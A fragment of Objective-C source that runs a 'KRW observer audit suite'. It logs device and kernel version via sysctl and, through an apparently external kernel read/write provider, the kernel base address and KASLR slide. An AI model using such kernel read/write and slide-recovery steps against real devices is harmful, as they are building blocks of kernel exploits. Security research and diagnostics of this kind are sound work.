    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0) {
        return nil;
    }
    char *buf = (char *)calloc(1, size + 1);
    if (!buf) return nil;
    if (sysctlbyname(name, buf, &size, NULL, 0) != 0) {
        free(buf);
        return nil;
    }
    NSString *res = [NSString stringWithUTF8String:buf];
    free(buf);
    return res;
}

static void run_info_query_and_masking_audit(NSMutableArray<NSString *> *logs) {
    observer_log(logs, @"[Stage 2] Host & kernel surface diagnostics (sysctl / Mach host APIs)");

    NSString *osrelease = read_sysctl_string("kern.osrelease") ?: @"unknown";
    NSString *osversion = read_sysctl_string("kern.osversion") ?: @"unknown";
    NSString *machine   = read_sysctl_string("hw.machine") ?: @"unknown";
    NSString *model     = read_sysctl_string("hw.model") ?: @"unknown";

    observer_log(logs, @"[Stage 2] hw.machine=%@ hw.model=%@ kern.osrelease=%@ kern.osversion=%@",
                 machine, model, osrelease, osversion);

    char transportStatus[256] = {0};
    bool transportOk = krw_observer_probe_transport_status(transportStatus, sizeof(transportStatus));
    observer_log(logs, @"[Stage 2] Transport probe: %s (ok=%d)", transportStatus, transportOk);

    uint64_t kbase = krw_observer_get_kernel_base();
    uint64_t kslide = krw_observer_get_kernel_slide();
    observer_log(logs, @"[Stage 2] Provider backend=%s kbase=0x%llx kslide=0x%llx",
                 krw_observer_active_backend_name(), kbase, kslide);
}

NSArray<NSString *> *krw_observer_run_audit_suite(void) {
    NSMutableArray<NSString *> *logs = [NSMutableArray array];
    observer_log(logs, @"[Stage 1] Starting KRW observer audit suite");
    run_info_query_and_masking_audit(logs);
    observer_log(logs, @"[Stage 3] Audit completed (ready=%d, last_err=%s)",
                 krw_observer_is_ready(), krw_observer_last_error());
    return [logs copy];
}
